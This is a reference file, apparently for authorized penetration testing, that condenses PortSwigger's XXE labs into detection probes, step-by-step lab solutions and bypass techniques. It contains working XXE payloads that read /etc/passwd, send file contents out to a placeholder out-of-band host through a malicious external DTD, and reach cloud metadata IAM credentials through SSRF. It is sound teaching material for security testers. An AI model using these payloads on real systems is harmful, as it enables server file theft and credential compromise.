# XXE Injection

Reference-only distillation of PortSwigger Web Security Academy XXE material.
This file never grants authorization for any target. Test only assets you are
explicitly authorized to test, inside the program's stated scope and rules.
No PortSwigger account was created and no lab was attempted, solved, or
submitted for this distillation.

## Sources — official topic page URL(s) + date read (2026-11-14).

Date read: 2026-11-14. All content below is summarized in the author's own
words from the official pages listed here; short phrases and payload strings
are quoted as functional strings only.

Topic pages:

- Main XXE topic page (fetched in full via browser.open, 2026-11-14):
  https://portswigger.net/web-security/xxe
- Blind XXE sub-page (URL verified via official search results; full-page
  fetch failed with an upstream 429 on 2026-11-14 and was not retried —
  see Coverage):
  https://portswigger.net/web-security/xxe/blind
- All-labs index (fetched via browser.open, 2026-11-14; the lab list did
  not render in the text fetch — see Coverage):
  https://portswigger.net/web-security/all-labs#xml-external-entity-xxe-injection

Lab pages (URLs copied verbatim from official search results; lab
descriptions, levels, and solution steps verified from official-page
search excerpts on 2026-11-14):

1. https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files
2. SSRF lab page URL — not returned verbatim by any official search
   result on 2026-11-14, so no URL is recorded here rather than a guessed
   one. Lab description and steps were verified from official excerpts
   quoted in search results (see Test case 2).
3. https://PORTSWIGGER.NET/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction
4. https://PORTSWIGGER.NET/web-security/xxe/blind/lab-xxe-with-out-of-band-interaction-using-parameter-entities
5. https://portswigger.net/web-security/xxe/blind/lab-xxe-with-out-of-band-exfiltration
6. https://portswigger.net/web-security/xxe/blind/lab-xxe-with-data-retrieval-via-error-messages
7. https://portswigger.net/web-security/xxe/lab-xinclude-attack
8. https://portswigger.net/web-security/xxe/lab-xxe-via-file-upload
9. https://portswigger.net/web-security/xxe/blind/lab-xxe-trigger-error-message-by-repurposing-local-dtd

Placeholder convention used throughout this file: `<YOUR-OOB-HOST>` means
your own out-of-band listener hostname (for example your own Burp
Collaborator subdomain or your own server). Never point OOB payloads at a
third party's infrastructure. `YOUR-DTD-URL` means a URL on a server you
control (or the lab-provided exploit server, inside a lab) serving your
malicious DTD file.

## When and where to test — features/parameters/contexts, when each test applies.

Core idea (summarized from the topic page): applications that move data as
XML almost always parse it with a standard library or platform API. The XML
specification includes features the application may never intend to use —
notably external entities, whose values are loaded from a file path or URL
outside the DTD in which they are declared. If the parser resolves them,
attacker-supplied XML can read server files and make the server issue
requests to systems it can reach.

Visible XML surface — test first:

- Any request whose body is XML: stock-check / lookup features, SOAP
  requests, RSS/feed ingestion, XML APIs, XML import/export, and any
  endpoint sending `application/xml` or `text/xml`. In the labs this is
  the `POST /product/stock` "Check stock" feature with a body such as
  `<stockCheck><productId>381</productId></stockCheck>`.
- Every data node matters: real XML bodies usually contain many values,
  and any one of them may be the one echoed in the response. Test each
  data node individually by placing the entity reference in that node
  alone and watching for the entity value in the response. A negative on
  one node is not a negative for the endpoint.

Hidden XML surface — test when no XML is visible in traffic:

- Server-side embedding: user input is placed into an XML document on
  the server and that document is then parsed (the topic page's example
  is input embedded in a back-end SOAP request). You control only one
  value, not the whole document, so classic `DOCTYPE` injection is not
  available — use XInclude (see Test case 7).
- Content-type tolerance: an endpoint that normally takes
  `application/x-www-form-urlencoded` (or JSON) may still accept and
  parse an XML body if you change the `Content-Type` and reformat the
  body. If the reformatted request produces the same functional result,
  the body is being parsed as XML and the full XXE lane opens. The
  official example covers form-encoded to `text/xml`; applying the same
  check to a JSON body (reformat as XML, change the content type, look
  for equivalent behaviour) is the same principle applied to a second
  body format.
- File upload: uploads processed server-side can carry XML even when
  the feature looks like plain file handling. XML-based formats named
  on the topic page are office documents (DOCX) and images (SVG). An
  image feature expecting PNG/JPEG may still pass an SVG to an image
  library that parses XML — use the SVG lane (see Test case 8). The
  same reasoning applies to any uploaded format that is XML or contains
  XML subcomponents.
- XML-based functionality generally: the topic page notes XML is only a
  transfer format, so XML-handling features should also be checked for
  other injection classes (XSS, SQL injection), encoding payloads with
  XML escape sequences where needed to keep the document well-formed.
  That cross-check is out of scope for this XXE-only file, but a
  well-formed-XML constraint applies to every payload here: a payload
  that breaks XML syntax proves nothing.

Which technique applies when:

- Entity value reflected in the response → classic in-band file
  retrieval (Test case 1) and in-band SSRF (Test case 2).
- Nothing reflected, but the server can reach your OOB host → blind
  OOB detection (Test cases 3–4), then OOB exfiltration via a malicious
  external DTD (Test case 5).
- Nothing reflected, but parser error messages are returned →
  error-based retrieval via an external DTD (Test case 6).
- Nothing reflected, OOB/egress blocked, but parser errors are
  returned → local DTD repurposing (Test case 9). This is the
  no-egress fallback; it needs a suitable DTD file already present on
  the server filesystem.
- Only one value controlled inside a server-built document → XInclude
  (Test case 7).
- Upload/processing lane, no direct XML input → SVG upload (Test
  case 8).
- Regular (general) entities blocked or rejected, parameter entities
  still processed → parameter-entity OOB detection (Test case 4) and
  the parameter-entity DTD chains (Test cases 5, 6, 9).

## Detection probes — ordered minimal-to-deep probes with expected signals (incl. OOB detection via own collaborator, error signals, entity-definition tests).

Run in order. Stop and escalate as soon as a probe proves external
resolution; do not skip ahead to exfiltration chains before a cheaper
probe has established what the parser does. Use a fresh, unique OOB
subdomain/token per probe so a callback can only belong to that probe.
Record the baseline response for the unmodified request first — every
signal below is judged against that baseline.

Probe 0 — Baseline and well-formedness check.

- Send the normal request unchanged; record status, body, and timing.
- Send the same XML with a trivial benign change (for example a
  different numeric value). Confirm the application still processes it
  normally. If benign XML is rejected outright, later negatives may
  reflect a broken document rather than a hardened parser.

Probe 1 — Entity-definition test (does the parser process a DOCTYPE
and expand entities at all?).

- Add an internal (non-external) entity and reference it in one data
  node:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY probe "XXE-PROBE-MARKER"> ]>
<stockCheck><productId>&probe;</productId></stockCheck>
```

- Adapt element names to the target's real XML. Test one node at a
  time.
- Signal: the marker string appears in the response where the node
  value is echoed → the parser accepts a `DOCTYPE` and expands
  entities. This alone does NOT prove XXE; it only proves entity
  processing is live. Move to Probe 2.
- No marker, unchanged behaviour, or a parser error → the parser may
  strip/ignore the `DOCTYPE`, reject entities, or echo a different
  node. Try each remaining data node before concluding, then move to
  the OOB probes (a blind parser may still resolve externals without
  reflecting anything).

Probe 2 — Classic external-entity file retrieval (in-band).

- Define an external entity over a well-known, harmless OS file and
  reference it in one data node at a time:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

- Signal: file contents (or a recognisable fragment) in the response,
  for example an "Invalid product ID:" style echo containing file
  lines → confirmed in-band XXE. Stop here for proof; escalate to
  Probe 2b (SSRF) only within authorized scope.
- Parser error naming the file/path → parser attempted resolution;
  note the exact error text and move to Probe 7 (error channel).
- No reflection and no error → blind or blocked; continue to Probe 3.
  Do not treat this as a negative yet.

Probe 2b — SSRF check (only after in-band XXE is confirmed, and only
against in-scope internal targets).

- Replace the `file://` URI with an `http://` URL and reference the
  entity in a reflected node (see Payloads §SSRF). Signal: the fetched
  URL's response appears inside the application's response → two-way
  SSRF. No reflection of the fetched content does not rule out blind
  SSRF; use Probe 3 against your own OOB host to test outbound
  requests without touching internal systems.

Probe 3 — Blind OOB detection with a regular external entity.

- Point an external entity at your own OOB host and reference it in a
  data value:

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://<YOUR-OOB-HOST>"> ]>
```

  with `&xxe;` placed in a data node. Poll your OOB listener.
- Signal: a DNS lookup and/or HTTP request arrives at your host →
  blind XXE confirmed (the parser resolved the external entity and
  issued a network request). DNS-only still counts as a positive
  interaction signal; HTTP confirms a full fetch attempt.
- No interaction: wait, re-poll, and re-send once (OOB delivery can
  lag). Still nothing → try Probe 4 before concluding; regular
  entities may be filtered while parameter entities are not.

Probe 4 — Blind OOB detection via XML parameter entities.

- Use a parameter entity (declared with `%` before the name,
  referenced as `%name;` inside the DTD only). The reference lives
  inside the `DOCTYPE`, not in the document body:

```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://<YOUR-OOB-HOST>"> %xxe; ]>
```

- Signal: DNS/HTTP interaction at your OOB host → blind XXE
  confirmed via the parameter-entity path, even where regular
  entities are blocked. This is the bypass for input validation or
  parser hardening that blocks ordinary external entities.
- No interaction → the parser may block external DTD/entity
  resolution entirely, or egress may be blocked. Continue with
  Probes 5–7, which do not depend on egress.

Probe 5 — XInclude probe (fragment control / embedded-input case).

- Where you control only a single value that is embedded server-side,
  set that value to an XInclude directive (see Payloads §XInclude).
  Use `parse="text"` for non-XML files.
- Signal: file contents in the response → XInclude-based file
  retrieval confirmed. No signal → XInclude support may be disabled;
  this probe failing does not clear the classic XXE lanes.

Probe 6 — Hidden-surface probes (content-type switch and upload).

- Content-type switch: take a working form-encoded (or JSON) request,
  change `Content-Type` to `text/xml`, reformat the body as the
  equivalent XML, and send. Signal: the same functional result as the
  original request → the body is parsed as XML; restart Probes 1–4
  against the XML form of the request.
- Upload: upload a benign SVG (valid SVG, no entity) to any image
  upload/processing feature and confirm it is accepted and processed.
  Then upload the SVG entity probe from Payloads §SVG. Signal: file
  contents rendered in the processed image / returned image content →
  XXE via upload confirmed.

Probe 7 — Error-signal probe (does the application return parser
errors, and do they leak resolved content?).

- Send deliberately malformed XML and an external entity pointing at
  a nonexistent file/path, and compare errors against baseline.
- Signals to record verbatim:
  - Parser error echoing a file path, a `FileNotFound`-style message,
    or resolved content → error channel is live; proceed to the
    error-based chain (Test case 6, or Test case 9 if egress is
    blocked).
  - A security-worded rejection such as entities not being allowed →
    a defense is present and recognised the entity. Note the exact
    wording; try the parameter-entity form (Probe 4) and the
    XInclude form (Probe 5) as alternates.
  - Generic 500 / empty response with no parser detail → error
    channel is closed; rely on OOB signals only.
- A missing-file error that differs from a present-file response is
  also the discovery signal for the local-DTD lane: loading a
  candidate local DTD path that does not exist produces a
  not-found-type error, while a path that exists parses differently.
  See Test case 9.

Probe 8 — External-DTD exfiltration (deep, only after Probe 3 or 4
proves OOB resolution).

- Host a malicious DTD on your own server and invoke it with a
  parameter entity (Test case 5). Prefer a single-line proof file
  such as `/etc/hostname` for the OOB URL-embedding form: file
  contents containing newline characters can break the exfiltration
  URL, because some parsers validate the characters allowed in the
  fetched URL. Signal: the proof file's contents arrive in your
  OOB listener's DNS/HTTP interaction (for example as a query-string
  value) → blind exfiltration confirmed.

Probe 9 — Error-based exfiltration (deep, only after Probe 7 shows
returned parser errors).

- Host the error-triggering external DTD and invoke it (Test case 6).
  Signal: an error message in the response containing the proof
  file's contents embedded in a nonexistent filename → confirmed.
  If egress is blocked so no external DTD can be fetched, use the
  local-DTD variant instead (Test case 9 / Probe 10).

Probe 10 — Local-DTD discovery and repurposing (deepest, no-egress
fallback).

- Enumerate candidate local DTD paths by attempting to load each from
  within the internal DTD and comparing error behaviour (Probe 7
  signal). The GNOME/Yelp path in the labs is
  `/usr/share/yelp/dtd/docbookx.dtd`. Once a present DTD is found,
  identify one of its declared parameter entities (the lab entity is
  `ISOamso`), redefine it with the error-based chain, and invoke the
  local DTD (Test case 9). Signal: parser error containing the proof
  file's contents → confirmed with zero egress.

Negative discipline: a lane is negative only after its own probes ran
cleanly (well-formed XML, correct node, OOB listener verified live with
a control interaction). "No reflection" alone is never a negative —
it is the definition of blind XXE. Record which probes ran, what each
returned, and which lanes remain unproven (for example OOB untestable
because no listener was available) rather than collapsing them into
"not vulnerable".

## Test cases — one numbered entry per lab: lab name + level + technique taught + steps + key payload(s). Cover EVERY lab.

All "Check stock" labs share the same entry point: visit a product
page, click "Check stock", intercept the resulting POST request (in the
labs, `POST /product/stock` with an XML body), insert the entity
definition between the XML declaration and the root element, and — for
in-band labs — replace a data value with the entity reference. Steps
below are generalized to that pattern so they transfer to any XML
endpoint; element names (`stockCheck`, `productId`) are the labs'
names. In the labs, blind/OOB work uses Burp Collaborator's default
public server and/or the provided exploit server because the Academy
firewall blocks lab-to-arbitrary-external interaction; outside a lab,
use only your own OOB infrastructure.

### 1. Exploiting XXE using external entities to retrieve files — Apprentice

Technique taught: classic in-band XXE — define an external entity over
a server file and reference it in a data value that the application
echoes.

Steps:

1. Capture the XML request for the feature (lab: "Check stock").
2. Insert a `DOCTYPE` with an external entity between the XML
   declaration and the root element.
3. Replace one data value (lab: the `productId` number) with the
   entity reference `&xxe;`.
4. Read the response: the lab returns an "Invalid product ID:" style
   echo followed by the file contents.

Key payload:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

(The topic page uses `<!DOCTYPE foo [ ... ]>` with the same entity;
the `DOCTYPE` name varies between examples. If a strict parser
rejects the payload, retry with the `DOCTYPE` name set to the real
root element name.)

Proof file in the lab: `/etc/passwd`. General rule from the topic
page: test each data node individually — any echoed node can carry
the proof.

### 2. Exploiting XXE to perform SSRF attacks — Apprentice

Technique taught: XXE-to-SSRF — the external entity's `SYSTEM`
identifier is an `http://` URL instead of a `file://` path, so the
server fetches a back-end URL and (when the entity value is echoed)
the fetched response is returned inside the application's response,
giving two-way interaction with the back-end system. Without
reflection, the same mechanism yields blind SSRF.

Steps:

1. Capture the XML request as in Test case 1.
2. Insert a `DOCTYPE` with an external entity pointing at the target
   URL; reference `&xxe;` in the echoed data value.
3. Start at the service root and walk the path one segment at a time,
   using each response to choose the next segment. In the lab the
   server runs a simulated EC2 metadata endpoint at the default URL
   `http://169.254.169.254/`, and the walk is:
   `/` → `latest` → `/latest/` → `meta-data` →
   `/latest/meta-data/` → `iam` → `/latest/meta-data/iam/` →
   `security-credentials` → `/latest/meta-data/iam/security-credentials/`
   → `admin` → `/latest/meta-data/iam/security-credentials/admin`,
   which returns JSON containing the `SecretAccessKey`.
4. The lab is solved by the returned IAM secret; on a real target,
   stop at proof of server-side fetching and do not use any returned
   credential (see Safe-testing notes).

Key payloads:

```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://internal.vulnerable-website.com/"> ]>
```

Topic-page generic form (internal back-end URL), used with `&xxe;` in
a reflected data value. Lab walk form:

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

then the same shape with the URL advanced to
`http://169.254.169.254/latest/meta-data/iam/security-credentials/admin`
for the final step.

### 3. Blind XXE with out-of-band interaction — Practitioner

Technique taught: detecting blind XXE with out-of-band (OAST)
techniques. The feature parses XML but displays no result, so file
retrieval cannot be observed in-band. Instead the external entity
points at a system you control, and the resulting DNS lookup / HTTP
request proves the parser resolved the entity.

Steps:

1. Capture the XML request (lab: "Check stock", Burp Suite
   Professional with the Collaborator client).
2. Obtain your OOB subdomain/payload from your own listener (lab:
   Burp Collaborator client).
3. Insert an external entity definition pointing at your OOB host
   between the XML declaration and the root element.
4. Replace the data value with `&xxe;` and send.
5. Poll the OOB listener; wait a few seconds and re-poll if nothing
   appears. DNS and HTTP interactions initiated by the application
   confirm the vulnerability.

Key payload:

```xml
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "http://<YOUR-OOB-HOST>"> ]>
<stockCheck><productId>&xxe;</productId></stockCheck>
```

(The topic page's blind section illustrates the same shape with an
attacker-controlled domain; the entity must be referenced in a data
value for this regular-entity form to be evaluated.)

### 4. Blind XXE with out-of-band interaction via XML parameter entities — Practitioner

Technique taught: parameter-entity OOB detection as the bypass when
regular external entities are blocked (by application input validation
or parser hardening). Parameter entities are declared with `%` before
the name and referenced with `%name;` — and they can only be
referenced elsewhere within the DTD. Declaring the parameter entity
and invoking it inside the `DOCTYPE` is enough to trigger the
outbound request; no body reference is needed.

Steps:

1. Capture the XML request. Note the lab blocks requests containing
   regular external entities — the Probe 3 form fails here.
2. Obtain your OOB subdomain/payload from your own listener.
3. Insert a parameter-entity definition pointing at your OOB host,
   followed by the parameter-entity reference, between the XML
   declaration and the root element.
4. Send and poll the OOB listener for DNS/HTTP interactions.

Key payload:

```xml
<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "http://<YOUR-OOB-HOST>"> %xxe; ]>
<stockCheck><productId>1</productId></stockCheck>
```

(Body values stay ordinary; the `%xxe;` reference inside the DTD
drives the fetch. The lab form uses the Collaborator subdomain in
place of `<YOUR-OOB-HOST>`.)

### 5. Exploiting blind XXE to exfiltrate data using a malicious external DTD — Practitioner

Technique taught: turning blind OOB detection into data exfiltration.
Detection alone (Test cases 3–4) proves resolution but returns no
data. Exfiltration needs a second stage: host a malicious DTD on a
system you control, invoke it from the in-band payload, and let the
DTD itself read the file and embed its contents in a request back to
your OOB host. The external DTD is required because the chain nests a
parameter entity inside another parameter entity's definition, which
the XML specification permits in external DTDs but not in an internal
`DOCTYPE` subset.

Steps:

1. Obtain your OOB subdomain/payload from your own listener.
2. Write the malicious DTD (below) and host it at a URL you control
   (lab: the provided exploit server). The DTD reads the proof file
   into `%file`, dynamically declares a second parameter entity
   `%exfil` whose fetch URL embeds `%file`, then invokes both in
   sequence so the declaration happens before the fetch.
3. Capture the XML request and insert a parameter entity referring
   to your hosted DTD, followed by its reference, between the XML
   declaration and the root element.
4. Poll the OOB listener: the HTTP interaction's request (for
   example its query string) carries the file contents.

Key payloads — hosted malicious DTD file:

```dtd
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<YOUR-OOB-HOST>/?x=%file;'>">
%eval;
%exfil;
```

(`&#x25;` is the character reference for `%`; it prevents the `%`
inside the nested declaration from being expanded too early. The lab
uses `/etc/hostname` — a single-line file — because multi-line
contents can break the URL-embedding form; see Detection Probe 8.)

Key payload — in-band trigger:

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
```

Proof file in the lab: `/etc/hostname`, read back from the OOB
interaction.

### 6. Exploiting blind XXE to retrieve data via error messages — Practitioner

Technique taught: error-based blind XXE. When the application returns
XML parsing errors in its response, a malicious external DTD can force
an error whose message contains the sensitive data: read the file into
a parameter entity, then attempt to load a nonexistent file whose name
embeds that entity's value, so the resulting "file not found" style
error leaks the contents. No data leaves the server over the network
in the leak itself — but fetching the external DTD still requires
egress to your host (contrast Test case 9, which removes even that
requirement).

Steps:

1. Write the error-triggering DTD (below) and host it on a server
   you control (lab: "Go to exploit server", save the DTD file, note
   its URL).
2. Capture the XML request and insert a parameter entity referring
   to the hosted DTD, followed by its reference, between the XML
   declaration and the root element.
3. Read the response: an error message contains the proof file's
   contents embedded in the nonexistent filename.

Key payloads — hosted malicious DTD file (topic-page naming):

```dtd
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```

Lab naming variant (identical mechanism, different entity name and
nonexistent directory):

```dtd
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
%eval;
%exfil;
```

Key payload — in-band trigger (same shape as Test case 5):

```xml
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>
```

Proof file in the lab: `/etc/passwd`, returned inside the error
message. The chain's logic, step by step: `%file` holds the file
contents; `%eval` holds a dynamic declaration of the `%error`/`%exfil`
entity, which would load a nonexistent file named with `%file`'s
value; invoking `%eval` performs that declaration; invoking the new
entity attempts the load and triggers the leaking error.

### 7. Exploiting XInclude to retrieve files — Practitioner

Technique taught: XInclude as the XXE path when you cannot define a
`DOCTYPE`. The feature embeds user input inside a server-side XML
document that is subsequently parsed, so a classic attack is
impossible — but `XInclude`, the XML specification's mechanism for
building a document from sub-documents, can be placed inside any data
value. Reference the XInclude namespace and the target file path in
the single value you control.

Steps:

1. Capture the request for the feature (lab: "Check stock"; the
   request carries the value as an ordinary parameter, not as a full
   XML document).
2. Set the target parameter's value (lab: `productId`) to the
   XInclude directive below. URL-encode as required by the parameter
   encoding in transit; the server-side document must receive the
   directive intact.
3. Read the response: the file contents are included in the parsed
   document and returned.

Key payload (parameter value):

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

The `parse="text"` attribute is essential: by default XInclude tries
to parse the included document as XML, and `/etc/passwd` is not valid
XML, so the include must be forced to text mode. Proof file in the
lab: `/etc/passwd`.

### 8. Exploiting XXE via image file upload — Practitioner

Technique taught: XXE through an XML-based upload format. The feature
lets users attach avatar images to comments and processes them
server-side with the Apache Batik library. SVG is an XML format, so a
crafted SVG carrying a `DOCTYPE`/external entity reaches the XML
parser through the image pipeline even though no XML input is visible
in normal use.

Steps:

1. Create a local SVG file containing the XXE payload (below), with
   the entity referenced inside a rendered text element so the file
   contents appear when the image is processed/viewed.
2. Post a comment (lab: on a blog post) and upload the SVG as the
   avatar image.
3. View the comment / open the processed avatar: the image displays
   the proof file's contents. In the lab, the displayed hostname
   value is then submitted as the solution.

Key payload — SVG file content:

```xml
<?xml version="1.0" standalone="yes"?><!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]><svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1"><text font-size="16" x="0" y="16">&xxe;</text></svg>
```

Proof file in the lab: `/etc/hostname`. Dimensions and font size are
presentational; the functional parts are the `DOCTYPE`/entity, the
SVG root with its namespace, and `&xxe;` inside `<text>`. If the
upload pipeline renames, re-encodes, or rasterizes the image, the
entity may be resolved at processing time (check the processed
output) or stripped (try the OOB entity form from Probe 3 inside the
SVG to test resolution without relying on rendered text).

### 9. Exploiting XXE to retrieve data by repurposing a local DTD — Expert

Technique taught: error-based blind XXE with zero egress, by
repurposing a DTD file that already exists on the server. The
error-based chain (Test case 6) normally needs an external DTD
because nesting a parameter entity inside another parameter entity's
definition is permitted in external DTDs but not in an internal
`DOCTYPE` subset. The loophole: when a document's DTD mixes internal
and external declarations, the internal DTD may redefine entities
declared in the external DTD, and the nesting restriction is relaxed
for the redefined entity. If outbound connections are blocked, the
"external" DTD cannot come from a remote server — so it is loaded
from the local filesystem with `file://`, and one of its entities is
redefined to carry the error-based chain.

Steps:

1. Confirm the preconditions: the feature parses XML, displays no
   result, returns parser errors, and OOB/external-DTD fetching is
   blocked (Probes 3–4 and 7).
2. Locate a usable local DTD: attempt to load candidate DTD paths
   from within the internal DTD and compare error behaviour for
   present vs. absent files. The lab hint: systems using the GNOME
   desktop environment often have a DTD at
   `/usr/share/yelp/dtd/docbookx.dtd` containing an entity called
   `ISOamso`.
3. Identify a parameter entity declared in the found DTD that you
   can redefine (lab: `ISOamso`). The redefinition must name an
   entity the external DTD actually declares — redefining a
   nonexistent entity does not trigger the relaxed-nesting
   behaviour.
4. Submit the hybrid DTD (below): declare `%local_dtd` over the
   local file, redefine the chosen entity to contain the file-read
   + dynamic-declaration + error-trigger chain (with `%`, `&`, and
   `'` escaped as character references inside the redefinition so
   the nested declarations survive parsing), then invoke
   `%local_dtd;` so the external DTD is interpreted with the
   redefined value.
5. Read the response: a parser error contains the proof file's
   contents.

Key payload — discovery probe (present vs. absent DTD):

```xml
<!DOCTYPE foo [<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd"> %local_dtd; ]>
```

Key payload — full repurposing chain (lab form):

```xml
<!DOCTYPE message [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
<!ENTITY % ISOamso '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```

Character references: `&#x25;` = `%`, `&#x26;` = `&`, `&#x27;` = `'`.
The double layer of escaping (`&#x26;#x25;`) exists because the inner
declaration is itself inside a redefined entity value and must not
expand until the outer expansion runs.

Generic template (same mechanism, any local DTD + any declared
entity — the blind page illustrates it with
`/usr/local/app/schema.dtd` and an entity called `custom_entity`):

```xml
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///<LOCAL-DTD-PATH>">
<!ENTITY % <DECLARED-ENTITY-NAME> '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```

Proof file in the lab: `/etc/passwd`, returned inside the triggered
error message. Note on the lab title: the brief for this distillation
listed this lab as "Exploiting XXE by repurposing a local DTD"; the
official lab title is "Exploiting XXE to retrieve data by repurposing
a local DTD" (see Coverage).

## Bypass library — grouped by defense/parser: XXE parser/DTD tricks (parameter entities, local DTD repurposing, XInclude, SVG/image upload, content-type switching JSON-to-XML, error-based channels).

Defenses below are the ones the PortSwigger material itself presents
as the obstacle each technique overcomes. "Bypass" here means the
documented alternate XXE path for that parser/defense situation — not
a filter-evasion wordlist. No encoding/obfuscation bypass catalogue
beyond the character-reference escaping used inside DTD chains is
taught in the XXE pages; do not invent one from other topics.

### A. Parser reflects nothing (blind) — use an out-of-band channel

- Obstacle: defined entities are resolved but never returned, so
  in-band retrieval is impossible.
- Bypass: point the entity at your own OOB host (regular entity,
  Test case 3) and watch for DNS/HTTP interactions. Detection first,
  exfiltration second (Test case 5).
- Parser note: resolution and reflection are independent. A parser
  can be fully vulnerable while every response looks normal.

### B. Regular (general) entities blocked — use parameter entities

- Obstacle: input validation or parser hardening rejects ordinary
  external entities (for example a request containing a regular
  entity definition is blocked outright).
- Bypass: declare a parameter entity (`<!ENTITY % name SYSTEM "...">`)
  and invoke it inside the DTD (`%name;`). Parameter entities are
  only referenceable within the DTD, so the trigger lives entirely
  in the `DOCTYPE` subset and no body reference is needed (Test
  case 4). The same primitive underpins the external-DTD chains in
  Test cases 5, 6, and 9.
- Signal that this bypass worked: OOB interaction despite the
  regular-entity form failing.

### C. No DOCTYPE control (fragment embedded server-side) — use XInclude

- Obstacle: you control one value inside a document the server
  builds, so you cannot introduce or edit a `DOCTYPE` element.
- Bypass: place an `XInclude` directive in the controlled value
  (Test case 7). XInclude composes a document from sub-documents and
  needs only the namespace reference plus the file path.
- Parser note: the defense that stops this lane is disabling
  XInclude support in the parser. The topic page's prevention note
  names disabling external-entity resolution and disabling XInclude
  support as the two configuration steps that together close the
  classic lanes.
- File-type detail: add `parse="text"` when the target file is not
  valid XML; without it the parser attempts XML parsing of the
  included content and the include fails.

### D. No visible XML input — switch content type / upload XML-based formats

- Obstacle: normal traffic contains no XML, so the XXE surface is
  hidden.
- Bypass 1 — content-type switching: resend a working request with
  `Content-Type: text/xml` (or `application/xml`) and the body
  reformatted as the equivalent XML. Official example:

```http
POST /action HTTP/1.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 7

foo=bar
```

becomes:

```http
POST /action HTTP/1.0
Content-Type: text/xml
Content-Length: 52

<?xml version="1.0" encoding="UTF-8"?><foo>bar</foo>
```

  If the application tolerates the XML body and parses it, the
  hidden surface is reached by reformatting alone. Apply the same
  check to JSON bodies: reformat the JSON structure as XML, change
  the content type, and check for equivalent processing before
  injecting entities.
- Bypass 2 — file upload: submit an SVG (XML) where an image is
  expected, or an XML-containing office document where documents are
  processed (Test case 8). The processing library, not the upload
  form's expectations, decides whether XML is parsed. The lab's
  library is Apache Batik; on other targets, any server-side
  image/document processing is the candidate surface.
- Ordering: confirm the switched/uploaded benign form is processed
  normally before adding entities, so a rejection can be attributed
  to the entity rather than to the format change.

### E. Parameter entity cannot be nested inside another in the internal DTD — use an external DTD

- Obstacle: the exfiltration and error chains need a parameter
  entity defined inside another parameter entity's definition. The
  XML specification permits that in external DTDs but not in an
  internal `DOCTYPE` subset (some parsers tolerate it internally;
  many do not).
- Bypass: move the nested chain into a DTD file hosted on your own
  server and invoke it with a single parameter entity from the
  in-band payload (Test cases 5 and 6). The in-band payload stays
  flat; all nesting lives in the external file.
- Escaping that makes the nesting work: inside the external DTD,
  the nested declaration's `%` is written as `&#x25;` so it is not
  expanded when the outer entity is defined, but is expanded when
  the outer entity is invoked.

### F. External DTD / egress blocked — repurpose a local DTD and use the error channel

- Obstacle: no outbound connection is possible, so no remote DTD can
  be fetched and no OOB exfiltration can occur.
- Bypass: load a DTD that already exists on the server filesystem
  via `file://`, and redefine one of its declared entities with the
  error-based chain (Test case 9). The hybrid internal + external
  DTD relaxes the nesting restriction for the redefined entity, so
  the full chain runs inside the submitted document with zero
  egress. The leak itself travels in a returned parser error, so
  this lane also requires the error channel (group G).
- Discovery: enumerate candidate local DTD paths by loading each
  and comparing error behaviour; a present file and an absent file
  produce distinguishable parser responses. The lab's known-good
  path/entity pair is `/usr/share/yelp/dtd/docbookx.dtd` /
  `ISOamso` (GNOME/Yelp). Other systems have other DTDs; the
  technique generalizes to any local DTD whose declared entities
  you can name.

### G. No reflection but errors are returned — use the error-based channel

- Obstacle: blind, but the application returns XML parsing errors.
- Bypass: force an error whose message embeds the target data by
  loading a nonexistent file whose name contains the file contents
  (Test case 6 via external DTD; Test case 9 via local DTD). The
  nonexistent path (`/nonexistent/`, `/invalid/`) is arbitrary —
  its purpose is to make the parser complain about a filename that
  is, in fact, the exfiltrated content.
- Precondition check: confirm with Probe 7 that errors are actually
  returned before building the chain. A generic error page with no
  parser detail closes this lane.

### H. OOB exfiltration breaks on multi-line file contents — choose the file/channel to fit

- Obstacle: embedding file contents in an exfiltration URL can fail
  when the contents include characters the parser's URL fetching
